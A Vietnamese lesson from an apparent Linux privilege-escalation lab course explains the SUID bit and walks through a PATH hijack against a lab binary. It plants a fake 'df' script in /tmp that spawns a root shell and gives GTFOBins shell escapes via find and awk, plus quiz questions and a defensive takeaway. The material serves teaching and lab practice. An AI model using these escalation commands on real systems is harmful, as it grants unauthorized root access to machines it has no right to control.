# 3. SUID và PATH hijack

<div class="muc-tieu">

**Sau bài này bạn sẽ:** hiểu bit SUID, biết tìm file SUID bất thường, và khai thác một chương trình SUID gọi lệnh ngoài không an toàn bằng kỹ thuật PATH hijack.

**Lab:** container `suid`, cổng `2202`. **Flag:** `RTA{path_hijack_qua_file_suid}`

</div>

## Hiểu: bit SUID là gì

Bình thường, khi bạn chạy một chương trình, nó chạy dưới quyền *của bạn*. Bit **SUID** (Set User ID) thay đổi điều đó: file có bit SUID sẽ chạy dưới quyền **chủ sở hữu file**, bất kể ai chạy nó.

Vì sao cần? Một số tác vụ bắt buộc phải có quyền root dù người dùng thường gọi. Ví dụ `passwd`: bạn đổi mật khẩu của chính mình, nhưng việc ghi vào `/etc/shadow` cần quyền root. Nên `passwd` thuộc sở hữu root và có bit SUID.

Trong `ls -l`, bit SUID hiện thành chữ `s` ở vị trí quyền execute của chủ sở hữu:

```
-rwsr-xr-x 1 root root ... /usr/bin/passwd
   ^
   s = SUID, file này chạy với quyền root
```

Con số `4000` trong `find / -perm -4000` chính là bit SUID (hệ bát phân).

## Hiểu: vì sao SUID thành lỗ hổng

Bản thân SUID không xấu. Nó thành lỗ hổng khi **một chương trình SUID gọi một lệnh khác mà không chỉ rõ đường dẫn tuyệt đối.**

Khi chương trình gọi `system("df")` thay vì `system("/usr/bin/df")`, hệ điều hành phải *đi tìm* `df` trong danh sách thư mục ghi ở biến môi trường `PATH`. `PATH` do bạn — người chạy — kiểm soát. Nếu bạn chèn một thư mục của mình lên đầu `PATH` và đặt ở đó một file tên `df` do bạn viết, thì chương trình SUID (đang chạy bằng root) sẽ chạy `df` giả của bạn — với quyền root.

Đây gọi là **PATH hijack**: chiếm quyền quyết định "lệnh nào được gọi".

## Làm

### Bước 1 — Tìm file SUID bất thường

```bash
find / -perm -4000 -type f 2>/dev/null
```

So sánh với danh sách mặc định của một Debian sạch (`passwd`, `su`, `sudo`, `mount`, `umount`, `chsh`, `chfn`, `newgrp`, `gpasswd`...). Trên lab bạn sẽ thấy thêm một cái lạ:

```
/usr/local/bin/baocao
```

### Bước 2 — Hiểu nó làm gì

Chạy thử và quan sát:

```bash
/usr/local/bin/baocao
```

Nó in "Báo cáo dung lượng ổ đĩa" rồi hiện kết quả giống lệnh `df`. Dấu hiệu rõ: chương trình này *gọi `df` bên trong*. Nếu có thể, hãy xác nhận nó gọi `df` không kèm đường dẫn (trong bài này đúng là vậy — chương trình gọi `system("df -h /")`).

### Bước 3 — Dựng `df` giả và chiếm PATH

```bash
cd /tmp

# Tạo một "df" giả: thực chất là mở shell và in flag
cat > df <<'EOF'
#!/bin/sh
/bin/sh
EOF
chmod +x df

# Đẩy /tmp lên đầu PATH, rồi chạy lại chương trình SUID
export PATH=/tmp:$PATH
/usr/local/bin/baocao
```

Vì `baocao` chạy bằng root và đi tìm `df` theo `PATH`, nó tìm thấy `/tmp/df` của bạn trước — và chạy nó bằng quyền root. Bạn nhận được shell root:

```bash
id            # uid=0(root)
cat /root/flag.txt
```

## Hiểu thêm: SUID với GTFOBins

Ngoài PATH hijack, một file SUID còn nguy hiểm nếu nó là binary có trong GTFOBins. Nguyên lý giống bài sudo, chỉ khác là lạm dụng qua bit SUID. Ví dụ nếu `find` có bit SUID:

```bash
# Mục Sudo/SUID của find trên GTFOBins:
/usr/bin/find . -exec /bin/sh -p \; -quit
```

Chú ý `-p`: nó bảo shell *giữ nguyên quyền đặc biệt* (effective UID = root), nếu không nhiều shell sẽ tự hạ quyền. Luôn tra [GTFOBins](https://gtfobins.github.io/) mục **SUID** cho mọi binary SUID lạ bạn tìm thấy.

## Chứng minh

Lấy `RTA{path_hijack_qua_file_suid}` trên container `suid`.

**Câu hỏi vì sao:** Nếu lập trình viên viết `system("/usr/bin/df -h /")` thay vì `system("df -h /")`, thì PATH hijack còn hiệu quả không?

::: details Đáp án
Không. Đường dẫn tuyệt đối `/usr/bin/df` khiến hệ điều hành chạy đúng `df` thật, không tra `PATH` nữa, nên `df` giả của bạn không bao giờ được gọi. **Bài học phòng thủ:** chương trình đặc quyền phải luôn gọi lệnh ngoài bằng đường dẫn tuyệt đối và đặt lại `PATH` an toàn — hoặc tốt hơn là đừng gọi shell ngoài.
:::

## Tự kiểm tra

<div class="mcq">
<p class="mcq-q">1. Chữ <code>s</code> trong <code>-rwsr-xr-x</code> nghĩa là gì?</p>
<ul class="mcq-opts">
<li>Một symbolic link</li>
<li data-correct="true">Bit SUID — file chạy với quyền của chủ sở hữu</li>
<li>Sticky bit</li>
<li>File được chia sẻ qua mạng</li>
</ul>
<div class="mcq-exp">

SUID khiến file chạy với quyền chủ sở hữu (thường là root), không phải quyền người chạy.

</div>
</div>

<div class="mcq">
<p class="mcq-q">2. Vì sao <code>PATH</code> là thứ kẻ tấn công kiểm soát được?</p>
<ul class="mcq-opts">
<li data-correct="true">Là biến môi trường của người chạy, quyết định tìm lệnh ở thư mục nào</li>
<li>Do root đặt cứng, không ai đổi được</li>
<li>Chỉ áp dụng cho tiến trình của root</li>
<li>Nó được mã hóa nên an toàn</li>
</ul>
<div class="mcq-exp">

Chèn thư mục của mình lên đầu `PATH` và đặt file giả cùng tên → lệnh giả được gọi trước.

</div>
</div>

<div class="mcq">
<p class="mcq-q">3. Một file SUID thuộc root là <code>/usr/bin/awk</code>. Khai thác thế nào?</p>
<ul class="mcq-opts">
<li>Đổi tên awk thành sh</li>
<li>Chạy <code>awk --root /bin/sh</code></li>
<li>Không thể — awk không spawn được shell</li>
<li data-correct="true">Chạy <code>awk 'BEGIN{system("/bin/sh")}'</code></li>
</ul>
<div class="mcq-exp">

awk chạy lệnh ngoài; vì SUID root nên shell mở ra là root. Tra GTFOBins mục **SUID**.

</div>
</div>

<div class="mcq">
<p class="mcq-q">4. <code>-p</code> trong <code>/bin/sh -p</code> để làm gì?</p>
<ul class="mcq-opts">
<li>Chạy nền (background)</li>
<li data-correct="true">Giữ effective UID (quyền root), không để shell tự hạ quyền</li>
<li>In ra PID của shell</li>
<li>Yêu cầu nhập mật khẩu</li>
</ul>
<div class="mcq-exp">

Không có `-p`, nhiều shell tự bỏ đặc quyền về UID thực → mất quyền root vừa có.

</div>
</div>

→ Tiếp theo: [4. Linux capabilities](/linux-privesc/capabilities)
